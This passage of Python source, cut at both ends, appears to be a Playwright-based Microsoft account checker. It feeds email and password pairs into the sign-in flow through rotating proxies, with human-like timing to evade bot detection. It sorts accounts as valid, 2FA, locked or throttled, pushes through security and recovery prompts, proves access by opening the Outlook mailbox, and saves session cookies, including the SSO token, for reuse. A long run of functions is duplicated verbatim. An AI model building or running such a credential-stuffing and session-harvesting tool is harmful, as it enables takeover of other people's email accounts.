        time.sleep(0.6)
    t("BAD", "no password field inside %.0fs" % budget)
    return False


def _settle(page, t, budget=30.0):
    """Poll after the submit until something terminal is on screen."""
    end = time.time() + budget
    srf_since = None
    while time.time() < end:
        url = (page.url or "").lower()
        body = _body(page)
        if any(h in url for h in _SUCCESS_HOSTS) and not _on_login_host(url):
            t("NAV", "left the login host: %s" % page.url)
            return "left"
        if "stay signed in" in body:
            t("DOM", "stay-signed-in prompt")
            return "kmsi"
        # secure BEFORE locked and 2fa: that page carries both vocabularies.
        for token, group in (("no-account", _NOACCT), ("secure", _SECURE),
                             ("locked", _LOCK), ("2fa", _2FA),
                             ("throttle", _THROTTLE), ("passkey", _PASSKEY_ERR),
                             ("nudge", _NUDGE), ("bad-password", _BADPW)):
            hit = next((s for s in group if s in body), None)
            if hit:
                t("DOM", "signal: %s (%r)" % (token, hit))
                _probe(page, "signal-%s" % token, kind="signal", shot=True)
                return token
        if "post.srf" in url:
            if srf_since is None:
                srf_since = time.time()
                t("NAV", "sign-in POST in flight (post.srf)")
            elif (time.time() - srf_since) > POST_SRF_GRACE:
                t("WARN", "post.srf still in flight after %.0fs - proving on the "
                          "mailbox instead" % POST_SRF_GRACE)
                return "post-srf"
        else:
            srf_since = None
        time.sleep(0.8)
    t("WARN", "settle budget exhausted on %s" % page.url)
    return "timeout"


def _read_outcome(page, t):
    url = (page.url or "").lower()
    body = _body(page)

    if "stay signed in" in body:
        return "valid", "password accepted (stay-signed-in shown)"
    if any(h in url for h in _SUCCESS_HOSTS) and not _on_login_host(url):
        return "valid", "password accepted, left the login host"
    # account.live.com/recover ("Recover your account") is a recovery/security
    # gate, not a lock. It carries "unusual activity" in its body, which _LOCK
    # matches - so after a passkey recovery failed and the page moved to
    # Recover your account, _LOCK read it as `locked`. Check the shell URL
    # BEFORE _LOCK and _2FA.
    if _ar_shell(url):
        return "twofa", "account recovery gate demanded (url)"
    for sig in _NOACCT:
        if sig in body:
            return "invalid", "no such account"
    for sig in _SECURE:
        if sig in body:
            return "secure", "security check - identity verification demanded"
    for sig in _LOCK:
        if sig in body:
            return "locked", "locked, suspended or blocked"
    for sig in _2FA:
        if sig in body:
            return "twofa", "second factor demanded"
    for sig in _THROTTLE:
        if sig in body:
            return "throttle", "throttled - too many attempts, not a password verdict"
    for sig in _PASSKEY_ERR:
        if sig in body:
            return "passkey", "passkey attempt failed, password route exists"
    for sig in _NUDGE:
        if sig in body:
            return "nudge", "password accepted, recovery nudge shown"
    for sig in _BADPW:
        if sig in body:
            return "invalid", "password rejected"
    if "proofs" in url or "identity" in url or "fido" in url or "recover" in url:
        return "twofa", "second factor demanded (url)"
    return "unknown", "unrecognised page: %s" % (page.url or "?")


_MAIL_MARKERS = ('[data-app-section="MailList"]', "#folderPaneHeaderBar",
                 'button[aria-label="New mail"]', 'button[title="New mail"]',
                 '[data-automationid="MailList"]')
_MAIL_WORDS = ("inbox", "new mail", "folders")


def _mail_marker(page):
    for sel in _MAIL_MARKERS:
        try:
            loc = page.locator(sel).first
            if loc.count() and loc.is_visible():
                return sel
        except Exception:
            continue
    body = _body(page)
    for word in _MAIL_WORDS:
        if word in body:
            return "text:%s" % word
    return None


def _has_auth_cookie(ctx):
    try:
        names = {c.get("name") for c in ctx.cookies()}
    except Exception:
        return False
    return bool(names & AUTH_COOKIE_NAMES)


def _has_sso_cookie(ctx):
    """True only when __Host-MSAAUTHP is in the jar.

    The SSO token is minted after the recovery nudge and after stay-signed-in.
    A 2FA account that stopped at the factor never got it, so no mailbox proof
    can succeed: OWA only answers interaction_required and lands on the
    microsoft.com marketing page. The caller uses this to skip the wasted proof.
    """
    try:
        names = {c.get("name") for c in ctx.cookies()}
    except Exception:
        return False
    return "__Host-MSAAUTHP" in names


def _goto_mailbox(page, t, budget_ms=30000):
    # _settle returns on a body signal while the POST is still navigating, and a
    # goto fired into that is superseded (ERR_ABORTED) on every single account.
    try:
        page.wait_for_load_state("domcontentloaded", timeout=3000)
    except Exception:
        pass
    time.sleep(0.4)
    last = None
    for n in range(1, MAIL_GOTO_TRIES + 1):
        try:
            page.goto(MS_MAIL_URL, wait_until="commit", timeout=budget_ms)
            if n > 1:
                t("OK", "mailbox goto succeeded on attempt %d" % n)
            return True, None
        except Exception as exc:
            last = exc
            aborted = "ERR_ABORTED" in str(exc)
            if n == 1 and aborted:
                t("NAV", "mailbox goto superseded the sign-in navigation, retrying")
            else:
                t("WARN", "mailbox goto %d/%d failed (%s%s)"
                  % (n, MAIL_GOTO_TRIES, type(exc).__name__,
                     ", aborted" if aborted else ""))
            if n >= MAIL_GOTO_TRIES:
                break
            time.sleep(1.2 if aborted else 0.6)
    return False, last


def _confirm_mailbox(page, t, budget=MAIL_BUDGET, interstitial_retry=1):
    t("NAV", "opening the mailbox to prove the session")
    _probe(page, "mailbox-open", kind="signal", shot=False)
    ok, exc = _goto_mailbox(page, t)
    if not ok:
        return False, "mailbox navigation failed: %s" % exc
    end = time.time() + budget
    stable_since = None
    retried = 0
    while time.time() < end:
        url = (page.url or "").lower()
        if _on_login_host(url):
            t("BAD", "bounced back to sign-in")
            _probe(page, "mailbox-bounce", kind="signal", shot=True)
            return False, "bounced back to sign-in"
        if _password_visible(page):
            t("BAD", "password field on the mailbox URL")
            _probe(page, "mailbox-password", kind="signal", shot=True)
            return False, "bounced back to a password field"
        if _on_interstitial(url):
            _probe(page, "mailbox-interstitial", kind="signal", shot=True)
            if retried < int(interstitial_retry or 0):
                retried += 1
                t("WARN", "landed on the microsoft.com interstitial - OWA silent "
                          "auth did not complete, retrying the mail URL (%d/%d)"
                  % (retried, interstitial_retry))
                time.sleep(1.5)
                ok2, _exc2 = _goto_mailbox(page, t)
                if ok2:
                    continue
            t("BAD", "mailbox never loaded, stuck on the microsoft.com interstitial")
            return False, "bounced to the microsoft.com interstitial"
        if any(h in url for h in _SUCCESS_HOSTS):
            mark = _mail_marker(page)
            if mark:
                if stable_since is None:
                    stable_since = time.time()
                    t("DOM", "mailbox marker: %s" % mark)
                elif (time.time() - stable_since) >= MAIL_STABLE:
                    try:
                        ctx = page.context
                    except Exception:
                        ctx = None
                    if ctx is not None and not _has_auth_cookie(ctx):
                        t("WARN", "mailbox drew but carries no auth cookie")
                    t("OK", "mailbox proven (%s, held %.1fs)" % (mark, MAIL_STABLE))
                    _probe(page, "mailbox-proven", kind="outcome", shot=True)
                    return True, "mailbox opened (%s)" % mark
            else:
                stable_since = None
        time.sleep(0.5)
    t("WARN", "mailbox did not settle")
    _probe(page, "mailbox-timeout", kind="signal", shot=True)
    return False, "mailbox did not load"


# --------------------------------------------------------------------- the flow
def _login_once(page, email, password, mode, t, human=True):
    """One full sign-in. Returns (status, detail). Never raises."""
    t("STEP", "mode=%s" % mode)
    try:
        page.goto(MS_LOGIN_URL, wait_until="domcontentloaded", timeout=45000)
    except Exception as exc:
        t("BAD", "login page unreachable: %s" % exc)
        return "error", "could not open the login page: %s" % exc
    t("NAV", "at %s" % page.url)
    _probe(page, "landing")

    if mode == "passkey":
        ok = _virtual_authenticator(page.context, page)
        t("STEP", "virtual authenticator: %s" % ("registered" if ok else "FAILED"))

    email_sel, why = _await_email(page, t, EMAIL_BUDGET)
    if not email_sel:
        body = _body(page)
        t("WARN", "no email field (%s); url=%s" % (why or "timeout", page.url))
        if any(sig in body for sig in _NOACCT):
            return "invalid", "no such account"
        if any(sig in body for sig in _THROTTLE):
            return "throttle", "throttled before the address step"
        # secure BEFORE locked: the gate carries "unusual activity" too.
        if any(sig in body for sig in _SECURE):
            return "twofa", ("security check before the address step "
                             "(url=%s)" % page.url)
        if any(sig in body for sig in _LOCK):
            return "locked", "locked or unusual activity before the address step"
        if why == "passkey" or any(sig in body for sig in _PASSKEY):
            t("WARN", "passkey screen before any input")
            if not _wait_password(page, t, 15):
                return "twofa", "passkey screen, no password field"
            email_sel = None
        elif why == "blank":
            return "error", "blank login page - nothing painted (url=%s)" % page.url
        elif why == "shell":
            return "error", ("stuck on the account.live.com recovery shell "
                             "(url=%s)" % page.url)
        else:
            return "error", "email field never appeared (url=%s)" % page.url
    if email_sel:
        t("DOM", "email field: %s" % email_sel)
        if not _fill(page, email_sel, email, t, human):
            return "error", "could not fill the address"
        t("STEP", "address filled")
        _probe(page, "address-filled")

        took = None
        for _ in range(2):
            took = _click_escape(page, t, 1500)
            if took:
                break
            time.sleep(0.4)
        if took:
            t("STEP", "passkey skipped by link")
            if not _wait_password(page, t, 6):
                t("WARN", "link did not land on a password field, pressing Next")
                for sel in SEL_SUBMIT:
                    try:
                        page.click(sel, timeout=4000)
                        t("CLICK", "next pressed after the link")
                        break
                    except Exception:
                        continue
        else:
            t("STEP", "no escape link on this page, pressing Next")
            if human:
                _jitter(HUMAN_STEP)
            for sel in SEL_SUBMIT:
                try:
                    page.click(sel, timeout=5000)
                    t("CLICK", "next pressed")
                    break
                except Exception:
                    continue
        _probe(page, "after-next")

    if not _wait_password(page, t, 30):
        body = _body(page)
        if any(sig in body for sig in _NOACCT):
            return "invalid", "no such account"
        if any(sig in body for sig in _THROTTLE):
            return "throttle", "throttled - too many attempts, no password field"
        if any(sig in body for sig in _SECURE):
            return "twofa", "security check, no password field"
        if any(sig in body for sig in _LOCK):
            return "locked", "locked or unusual activity, no password field"
        if any(sig in body for sig in _PASSKEY):
            return "twofa", "passkey screen would not release a password field"
        if any(h in (page.url or "").lower() for h in _SUCCESS_HOSTS):
            return "valid", "already signed in"
        return "error", "password field never appeared"

    pw_sel = _password_visible(page)
    if not pw_sel:
        return "error", "password field vanished before it could be filled"
    if not _fill(page, pw_sel, password, t, human):
        return "error", "could not fill the password"
    t("STEP", "password filled")
    _probe(page, "password-filled")

    if not _submit(page, t, pw_sel, human):
        return "error", "could not submit the password"
    _probe(page, "submitted")

    token = _settle(page, t, 30)

    recoveries = 0
    while token == "passkey" and recoveries < PASSKEY_RECOVER:
        recoveries += 1
        t("WARN", "passkey page after the submit - recovery %d/%d"
          % (recoveries, PASSKEY_RECOVER))
        if not _wait_escape(page, t):
            t("WARN", "no escape on the passkey page after %.0fs" % ESCAPE_WAIT)
            break
        if not _wait_password(page, t, 8):
            t("WARN", "escape did not reach a password field")
            break
        again = _password_visible(page)
        if not again or not _fill(page, again, password, t, human):
            t("WARN", "could not re-enter the password")
            break
        _probe(page, "passkey-retry-%d" % recoveries, kind="signal")
        if not _submit(page, t, again, human):
            break
        token = _settle(page, t, 30)

    # The nudge comes FIRST: it is not a factor, the SSO token is behind it, and
    # pressing it can reveal the security gate - which the old order never
    # noticed, because the secure loop had already run.
    if token == "nudge":
        t("STEP", "recovery nudge - pressing through for the SSO token")
        token = _nudge_forward(page, t)
        t("STEP", "after the nudge: %s" % token)

    # The security-info gate is one click from a proof picker - but the click has
    # to actually move the page. _press_secure selects a proof, presses, and
    # judges the press by a fingerprint, so a gate that re-renders itself is not
    # mistaken for progress; _settle_secure ends the wait the moment the page
    # stops changing instead of spending 30 s on it.
    secure_rounds = 0
    secure_held = False
    while token == "secure" and secure_rounds < SECURE_RECOVER:
        secure_rounds += 1
        t("WARN", "security check page - pressing through %d/%d"
          % (secure_rounds, SECURE_RECOVER))
        if not _press_secure(page, t):
            if secure_rounds < SECURE_RECOVER:
                # The first press may only have rendered the proof list.
                t("STEP", "another go from the same screen")
                time.sleep(1.0)
                continue
            secure_held = True
            t("WARN", "the security page held after %d press(es)" % secure_rounds)
            break
        token = _settle_secure(page, t)
        t("STEP", "after the security check: %s" % token)
        if token == "held":
            secure_held = True
            break
        if token == "nudge":
            t("STEP", "another nudge after the gate - pressing through")
            token = _nudge_forward(page, t)
            t("STEP", "after the second nudge: %s" % token)

    t("STEP", "settled as %s" % token)

    if token == "kmsi":
        _press_yes(page, t)
        time.sleep(1.5)

    status, detail = _read_outcome(page, t)
    if status == "secure":
        status = "twofa"
        if secure_held:
            detail = ("security check held - identity verification demanded and "
                      "the page did not advance")
        else:
            detail = "security check held - identity verification demanded"

    t("STEP", "read as %s (%s)" % (status, detail))
    _probe(page, "outcome-%s" % status, kind="outcome")

    if status == "throttle":
        return "throttle", detail

    if status in ("valid", "twofa", "nudge", "passkey", "unknown"):
        # A twofa account has no session to prove: the password was accepted,
        # the factor is outstanding, and __Host-MSAAUTHP is not minted until the
        # factor is answered. OWA can only answer interaction_required and land
        # on the microsoft.com marketing page - the proof cannot succeed, so it
        # is skipped when the SSO cookie is absent. When the cookie IS present,
        # the short twofa leash still runs because the session may be real.
        if status == "twofa":
            try:
                _ctx = page.context
            except Exception:
                _ctx = None
            if _ctx is not None and not _has_sso_cookie(_ctx):
                t("STEP", "twofa without __Host-MSAAUTHP - skipping the mailbox "
                          "proof, it cannot open")
                return "twofa", detail
            ok, why = _confirm_mailbox(page, t, MAIL_BUDGET_TWOFA, 0)
        else:
            ok, why = _confirm_mailbox(page, t, MAIL_BUDGET,
                                       MAIL_INTERSTITIAL_RETRY)
        if ok:
            return "valid", detail + " / " + why
        if status == "valid":
            return "twofa", "password accepted, mailbox blocked: " + why
        if status == "nudge":
            return "nudge", "password accepted, mailbox blocked: " + why
        if status == "passkey":
            return "twofa", "passkey page held, mailbox blocked: " + why
        return status, detail + " / mailbox: " + why

    return status, detail


def login(page, email, password, mode="block", trace=None, email_label="",
          attempts=ATTEMPTS, human=True):
    """Run the sign-in, retrying a rejection once. Returns (status, detail).

    `throttle` is never retried: a retry is another attempt against a counter
    that is already full.
    """
    def t(level, msg):
        if callable(trace):
            try:
                trace(level, msg)
            except Exception:
                pass

    attempts = max(1, int(attempts or 1))
    status, detail = "error", ""
    for n in range(1, attempts + 1):
        if n > 1:
            t("STEP", "--- attempt %d/%d on a fresh load ---" % (n, attempts))
        status, detail = _login_once(page, email, password, mode, t, human)
        if status not in ("invalid", "throttle"):
            if n > 1:
                detail = "%s (attempt %d)" % (detail, n)
            return status, detail
        if status == "throttle":
            t("WARN", "attempt %d throttled - not retrying: %s" % (n, detail))
            return status, detail
        t("WARN", "attempt %d refused: %s" % (n, detail))
    return "invalid", "%s (confirmed on %d attempts)" % (detail, attempts)


_MAIL_MARKERS = ('[data-app-section="MailList"]', "#folderPaneHeaderBar",
                 'button[aria-label="New mail"]', 'button[title="New mail"]',
                 '[data-automationid="MailList"]')
_MAIL_WORDS = ("inbox", "new mail", "folders")


def _mail_marker(page):
    for sel in _MAIL_MARKERS:
        try:
            loc = page.locator(sel).first
            if loc.count() and loc.is_visible():
                return sel
        except Exception:
            continue
    body = _body(page)
    for word in _MAIL_WORDS:
        if word in body:
            return "text:%s" % word
    return None


def _has_auth_cookie(ctx):
    try:
        names = {c.get("name") for c in ctx.cookies()}
    except Exception:
        return False
    return bool(names & AUTH_COOKIE_NAMES)


def _has_sso_cookie(ctx):
    """True only when __Host-MSAAUTHP is in the jar.

    The SSO token is minted after the recovery nudge and after stay-signed-in.
    A 2FA account that stopped at the factor never got it, so no mailbox proof
    can succeed: OWA only answers interaction_required and lands on the
    microsoft.com marketing page. The caller uses this to skip the wasted proof.
    """
    try:
        names = {c.get("name") for c in ctx.cookies()}
    except Exception:
        return False
    return "__Host-MSAAUTHP" in names


def _goto_mailbox(page, t, budget_ms=30000):
    # _settle returns on a body signal while the POST is still navigating, and a
    # goto fired into that is superseded (ERR_ABORTED) on every single account.
    try:
        page.wait_for_load_state("domcontentloaded", timeout=3000)
    except Exception:
        pass
    time.sleep(0.4)
    last = None
    for n in range(1, MAIL_GOTO_TRIES + 1):
        try:
            page.goto(MS_MAIL_URL, wait_until="commit", timeout=budget_ms)
            if n > 1:
                t("OK", "mailbox goto succeeded on attempt %d" % n)
            return True, None
        except Exception as exc:
            last = exc
            aborted = "ERR_ABORTED" in str(exc)
            if n == 1 and aborted:
                t("NAV", "mailbox goto superseded the sign-in navigation, retrying")
            else:
                t("WARN", "mailbox goto %d/%d failed (%s%s)"
                  % (n, MAIL_GOTO_TRIES, type(exc).__name__,
                     ", aborted" if aborted else ""))
            if n >= MAIL_GOTO_TRIES:
                break
            time.sleep(1.2 if aborted else 0.6)
    return False, last


def _confirm_mailbox(page, t, budget=MAIL_BUDGET, interstitial_retry=1):
    t("NAV", "opening the mailbox to prove the session")
    _probe(page, "mailbox-open", kind="signal", shot=False)
    ok, exc = _goto_mailbox(page, t)
    if not ok:
        return False, "mailbox navigation failed: %s" % exc
    end = time.time() + budget
    stable_since = None
    retried = 0
    while time.time() < end:
        url = (page.url or "").lower()
        if _on_login_host(url):
            t("BAD", "bounced back to sign-in")
            _probe(page, "mailbox-bounce", kind="signal", shot=True)
            return False, "bounced back to sign-in"
        if _password_visible(page):
            t("BAD", "password field on the mailbox URL")
            _probe(page, "mailbox-password", kind="signal", shot=True)
            return False, "bounced back to a password field"
        if _on_interstitial(url):
            _probe(page, "mailbox-interstitial", kind="signal", shot=True)
            if retried < int(interstitial_retry or 0):
                retried += 1
                t("WARN", "landed on the microsoft.com interstitial - OWA silent "
                          "auth did not complete, retrying the mail URL (%d/%d)"
                  % (retried, interstitial_retry))
                time.sleep(1.5)
                ok2, _exc2 = _goto_mailbox(page, t)
                if ok2:
                    continue
            t("BAD", "mailbox never loaded, stuck on the microsoft.com interstitial")
            return False, "bounced to the microsoft.com interstitial"
        if any(h in url for h in _SUCCESS_HOSTS):
            mark = _mail_marker(page)
            if mark:
                if stable_since is None:
                    stable_since = time.time()
                    t("DOM", "mailbox marker: %s" % mark)
                elif (time.time() - stable_since) >= MAIL_STABLE:
                    try:
                        ctx = page.context
                    except Exception:
                        ctx = None
                    if ctx is not None and not _has_auth_cookie(ctx):
                        t("WARN", "mailbox drew but carries no auth cookie")
                    t("OK", "mailbox proven (%s, held %.1fs)" % (mark, MAIL_STABLE))
                    _probe(page, "mailbox-proven", kind="outcome", shot=True)
                    return True, "mailbox opened (%s)" % mark
            else:
                stable_since = None
        time.sleep(0.5)
    t("WARN", "mailbox did not settle")
    _probe(page, "mailbox-timeout", kind="signal", shot=True)
    return False, "mailbox did not load"


# --------------------------------------------------------------------- the flow
def _login_once(page, email, password, mode, t, human=True):
    """One full sign-in. Returns (status, detail). Never raises."""
    t("STEP", "mode=%s" % mode)
    try:
        page.goto(MS_LOGIN_URL, wait_until="domcontentloaded", timeout=45000)
    except Exception as exc:
        t("BAD", "login page unreachable: %s" % exc)
        return "error", "could not open the login page: %s" % exc
    t("NAV", "at %s" % page.url)
    _probe(page, "landing")

    if mode == "passkey":
        ok = _virtual_authenticator(page.context, page)
        t("STEP", "virtual authenticator: %s" % ("registered" if ok else "FAILED"))

    email_sel, why = _await_email(page, t, EMAIL_BUDGET)
    if not email_sel:
        body = _body(page)
        t("WARN", "no email field (%s); url=%s" % (why or "timeout", page.url))
        if any(sig in body for sig in _NOACCT):
            return "invalid", "no such account"
        if any(sig in body for sig in _THROTTLE):
            return "throttle", "throttled before the address step"
        # secure BEFORE locked: the gate carries "unusual activity" too.
        if any(sig in body for sig in _SECURE):
            return "twofa", ("security check before the address step "
                             "(url=%s)" % page.url)
        if any(sig in body for sig in _LOCK):
            return "locked", "locked or unusual activity before the address step"
        if why == "passkey" or any(sig in body for sig in _PASSKEY):
            t("WARN", "passkey screen before any input")
            if not _wait_password(page, t, 15):
                return "twofa", "passkey screen, no password field"
            email_sel = None
        elif why == "blank":
            return "error", "blank login page - nothing painted (url=%s)" % page.url
        elif why == "shell":
            return "error", ("stuck on the account.live.com recovery shell "
                             "(url=%s)" % page.url)
        else:
            return "error", "email field never appeared (url=%s)" % page.url
    if email_sel:
        t("DOM", "email field: %s" % email_sel)
        if not _fill(page, email_sel, email, t, human):
            return "error", "could not fill the address"
        t("STEP", "address filled")
        _probe(page, "address-filled")

        took = None
        for _ in range(2):
            took = _click_escape(page, t, 1500)
            if took:
                break
            time.sleep(0.4)
        if took:
            t("STEP", "passkey skipped by link")
            if not _wait_password(page, t, 6):
                t("WARN", "link did not land on a password field, pressing Next")
                for sel in SEL_SUBMIT:
                    try:
                        page.click(sel, timeout=4000)
                        t("CLICK", "next pressed after the link")
                        break
                    except Exception:
                        continue
        else:
            t("STEP", "no escape link on this page, pressing Next")
            if human:
                _jitter(HUMAN_STEP)
            for sel in SEL_SUBMIT:
                try:
                    page.click(sel, timeout=5000)
                    t("CLICK", "next pressed")
                    break
                except Exception:
                    continue
        _probe(page, "after-next")

    if not _wait_password(page, t, 30):
        body = _body(page)
        if any(sig in body for sig in _NOACCT):
            return "invalid", "no such account"
        if any(sig in body for sig in _THROTTLE):
            return "throttle", "throttled - too many attempts, no password field"
        if any(sig in body for sig in _SECURE):
            return "twofa", "security check, no password field"
        if any(sig in body for sig in _LOCK):
            return "locked", "locked or unusual activity, no password field"
        if any(sig in body for sig in _PASSKEY):
            return "twofa", "passkey screen would not release a password field"
        if any(h in (page.url or "").lower() for h in _SUCCESS_HOSTS):
            return "valid", "already signed in"
        return "error", "password field never appeared"

    pw_sel = _password_visible(page)
    if not pw_sel:
        return "error", "password field vanished before it could be filled"
    if not _fill(page, pw_sel, password, t, human):
        return "error", "could not fill the password"
    t("STEP", "password filled")
    _probe(page, "password-filled")

    if not _submit(page, t, pw_sel, human):
        return "error", "could not submit the password"
    _probe(page, "submitted")

    token = _settle(page, t, 30)

    recoveries = 0
    while token == "passkey" and recoveries < PASSKEY_RECOVER:
        recoveries += 1
        t("WARN", "passkey page after the submit - recovery %d/%d"
          % (recoveries, PASSKEY_RECOVER))
        if not _wait_escape(page, t):
            t("WARN", "no escape on the passkey page after %.0fs" % ESCAPE_WAIT)
            break
        if not _wait_password(page, t, 8):
            t("WARN", "escape did not reach a password field")
            break
        again = _password_visible(page)
        if not again or not _fill(page, again, password, t, human):
            t("WARN", "could not re-enter the password")
            break
        _probe(page, "passkey-retry-%d" % recoveries, kind="signal")
        if not _submit(page, t, again, human):
            break
        token = _settle(page, t, 30)

    # The nudge comes FIRST: it is not a factor, the SSO token is behind it, and
    # pressing it can reveal the security gate - which the old order never
    # noticed, because the secure loop had already run.
    if token == "nudge":
        t("STEP", "recovery nudge - pressing through for the SSO token")
        token = _nudge_forward(page, t)
        t("STEP", "after the nudge: %s" % token)

    # The security-info gate is one click from a proof picker - but the click has
    # to actually move the page. _press_secure selects a proof, presses, and
    # judges the press by a fingerprint, so a gate that re-renders itself is not
    # mistaken for progress; _settle_secure ends the wait the moment the page
    # stops changing instead of spending 30 s on it.
    secure_rounds = 0
    secure_held = False
    while token == "secure" and secure_rounds < SECURE_RECOVER:
        secure_rounds += 1
        t("WARN", "security check page - pressing through %d/%d"
          % (secure_rounds, SECURE_RECOVER))
        if not _press_secure(page, t):
            if secure_rounds < SECURE_RECOVER:
                # The first press may only have rendered the proof list.
                t("STEP", "another go from the same screen")
                time.sleep(1.0)
                continue
            secure_held = True
            t("WARN", "the security page held after %d press(es)" % secure_rounds)
            break
        token = _settle_secure(page, t)
        t("STEP", "after the security check: %s" % token)
        if token == "held":
            secure_held = True
            break
        if token == "nudge":
            t("STEP", "another nudge after the gate - pressing through")
            token = _nudge_forward(page, t)
            t("STEP", "after the second nudge: %s" % token)

    t("STEP", "settled as %s" % token)

    if token == "kmsi":
        _press_yes(page, t)
        time.sleep(1.5)

    status, detail = _read_outcome(page, t)
    if status == "secure":
        status = "twofa"
        if secure_held:
            detail = ("security check held - identity verification demanded and "
                      "the page did not advance")
        else:
            detail = "security check held - identity verification demanded"

    t("STEP", "read as %s (%s)" % (status, detail))
    _probe(page, "outcome-%s" % status, kind="outcome")

    if status == "throttle":
        return "throttle", detail

    if status in ("valid", "twofa", "nudge", "passkey", "unknown"):
        # A twofa account has no session to prove: the password was accepted,
        # the factor is outstanding, and __Host-MSAAUTHP is not minted until the
        # factor is answered. OWA can only answer interaction_required and land
        # on the microsoft.com marketing page - the proof cannot succeed, so it
        # is skipped when the SSO cookie is absent. When the cookie IS present,
        # the short twofa leash still runs because the session may be real.
        if status == "twofa":
            try:
                _ctx = page.context
            except Exception:
                _ctx = None
            if _ctx is not None and not _has_sso_cookie(_ctx):
                t("STEP", "twofa without __Host-MSAAUTHP - skipping the mailbox "
                          "proof, it cannot open")
                return "twofa", detail
            ok, why = _confirm_mailbox(page, t, MAIL_BUDGET_TWOFA, 0)
        else:
            ok, why = _confirm_mailbox(page, t, MAIL_BUDGET,
                                       MAIL_INTERSTITIAL_RETRY)
        if ok:
            return "valid", detail + " / " + why
        if status == "valid":
            return "twofa", "password accepted, mailbox blocked: " + why
        if status == "nudge":
            return "nudge", "password accepted, mailbox blocked: " + why
        if status == "passkey":
            return "twofa", "passkey page held, mailbox blocked: " + why
        return status, detail + " / mailbox: " + why

    return status, detail


def login(page, email, password, mode="block", trace=None, email_label="",
          attempts=ATTEMPTS, human=True):
    """Run the sign-in, retrying a rejection once. Returns (status, detail).

    `throttle` is never retried: a retry is another attempt against a counter
    that is already full.
    """
    def t(level, msg):
        if callable(trace):
            try:
                trace(level, msg)
            except Exception:
                pass

    attempts = max(1, int(attempts or 1))
    status, detail = "error", ""
    for n in range(1, attempts + 1):
        if n > 1:
            t("STEP", "--- attempt %d/%d on a fresh load ---" % (n, attempts))
        status, detail = _login_once(page, email, password, mode, t, human)
        if status not in ("invalid", "throttle"):
            if n > 1:
                detail = "%s (attempt %d)" % (detail, n)
            return status, detail
        if status == "throttle":
            t("WARN", "attempt %d throttled - not retrying: %s" % (n, detail))
            return status, detail
        t("WARN", "attempt %d refused: %s" % (n, detail))
    return "invalid", "%s (confirmed on %d attempts)" % (detail, attempts)


# --------------------------------------------------------------------- public
def _take_session(row, ctx, email, out_dir, t):
    """Capture the jar and the storage_state. Used by any session status."""
    try:
        row["cookies"] = ctx.cookies()
    except Exception:
        row["cookies"] = []
    try:
        row["storage_state"] = ctx.storage_state()
    except Exception:
        row["storage_state"] = None
    if not row["cookies"] and not row["storage_state"]:
        return
    names = {c.get("name") for c in row["cookies"]}
    hosts = [h for h, part in split_by_host(row["cookies"]).items() if part]
    t("OK", "session captured: %d cookie(s), %d key, hosts=%s, SSO token=%s"
      % (len(row["cookies"]), len(key_cookies(row["cookies"])),
         ",".join(hosts) or "none",
         "yes" if "__Host-MSAAUTHP" in names else "MISSING"))
    if "__Host-MSAAUTHP" not in names:
        t("WARN", "no __Host-MSAAUTHP in the jar - a reload will ask for the "
                  "password again")
    row["files"] = save_session(row["cookies"], row["storage_state"], email,
                                out_dir)


def check_one(email, password, proxy=None, mode="block", out_dir=None,
              trace=None, human=True, warm=True):
    row = {"email": email, "password": password, "status": "error",
           "detail": "", "cookies": [], "storage_state": None, "files": {}}
    if sync_playwright is None:
        row["detail"] = "playwright is not installed"
        return row
    conf = parse_proxy(proxy) if isinstance(proxy, str) else proxy

    def t(level, msg):
        if callable(trace):
            try:
                trace(level, msg)
            except Exception:
                pass

    try:
        with sync_playwright() as pw:
            browser = _launch(pw, conf)
            ctx = _context(browser, mode)
            try:
                if warm:
                    prior = load_state(email, out_dir)
                    if prior:
                        try:
                            ctx.add_cookies(prior.get("cookies") or [])
                        except Exception:
                            pass
                page = ctx.new_page()
                status, detail = login(page, email, password, mode, trace,
                                       human=human)
                row["status"], row["detail"] = status, detail
                if status in CAPTURE_STATUSES:
                    _take_session(row, ctx, email, out_dir, t)
            finally:
                try:
                    ctx.close()
                except Exception:
                    pass
                try:
                    browser.close()
                except Exception:
                    pass
    except Exception as exc:
        row["status"] = "error"
        row["detail"] = "%s: %s" % (type(exc).__name__, exc)
    return row


def _inspect_cfg(inspect):
    if not inspect or not inspect.get("on"):
        return None
    caps = set(inspect.get("capture") or DEFAULT_CAPTURES) & set(CAPTURES)
    shots = set(inspect.get("shot_statuses") or ()) & set(STATUSES)
    try:
        cap_n = max(1, min(int(inspect.get("max_shots") or 10), 24))
    except Exception:
        cap_n = 10
    only = inspect.get("only")
    only = set(str(e).lower() for e in only) if only else None
    return {"capture": caps, "shot_statuses": shots, "max_shots": cap_n,
            "only": only, "root": inspect.get("root") or ""}


def run_batch(accounts, workers=2, proxies=None, mode="block", sticky=True,
              out_dir=None, progress=None, stop=None, trace=None,
              trace_path=None, inspect=None, inspect_note=None, human=True,
              warm=True, scores=None, on_result=None):
    """Many accounts. One browser per ACCOUNT, one fresh context per account.

    `sticky` pins a node per account and is the default because rotating a proxy
    mid-flow is the strongest bot signal there is. A transport retry still steps
    to the NEXT node, so a dead node is never retried on itself. `warm` reloads
    the account's own saved device profile first - on the FIRST attempt only: a
    retry that replays the same stale cookies is not a retry. `scores`
    (line -> 0-100) orders the pool best-first.

    Workers PULL from a shared cursor instead of taking a fixed slice, so four
    workers really do mean four accounts in flight and a fast worker takes the
    next account rather than idling behind its own slow neighbour.

    `on_result(email, status, detail, node)` fires once per finished account, so
    the caller can keep a resumable record while the run is still going. A
    fifth positional argument - the inspect bundle folder, when one exists - is
    passed too; a caller whose signature takes only four arguments keeps working
    through the TypeError fallback.
    """
    accounts = [a for a in (accounts or []) if a and a[0]]
    if not accounts:
        return []

    cfg = _inspect_cfg(inspect)

    def t(level, msg, who=""):
        line = "%s  [%-5s]  %s  %s" % (datetime_stamp(), level, who or "-", msg)
        append_trace(trace_path, line)
        if callable(trace):
            try:
                trace(level, msg, who, line)
            except Exception:
                pass

    if sync_playwright is None:
        for e, _p in accounts:
            t("BAD", "playwright is not installed", e)
        return [{"email": e, "password": p, "status": "error",
                 "detail": "playwright is not installed", "cookies": [],
                 "storage_state": None, "files": {}} for e, p in accounts]

    real = [p for p in (proxies or []) if p]
    pool = order_pool(real, scores, direct_fallback=any(is_direct(x) for x in real))
    workers = max(1, min(int(workers or 1), 6))
    total = len(accounts)
    results = [None] * total
    lock = threading.Lock()
    done = [0]
    cursor = [0]           # non-sticky round-robin
    nxt = [0]              # the shared account queue
    tries = (TRANSPORT_TRIES + 1) if len([p for p in pool if not is_direct(p)]) > 1 else 1

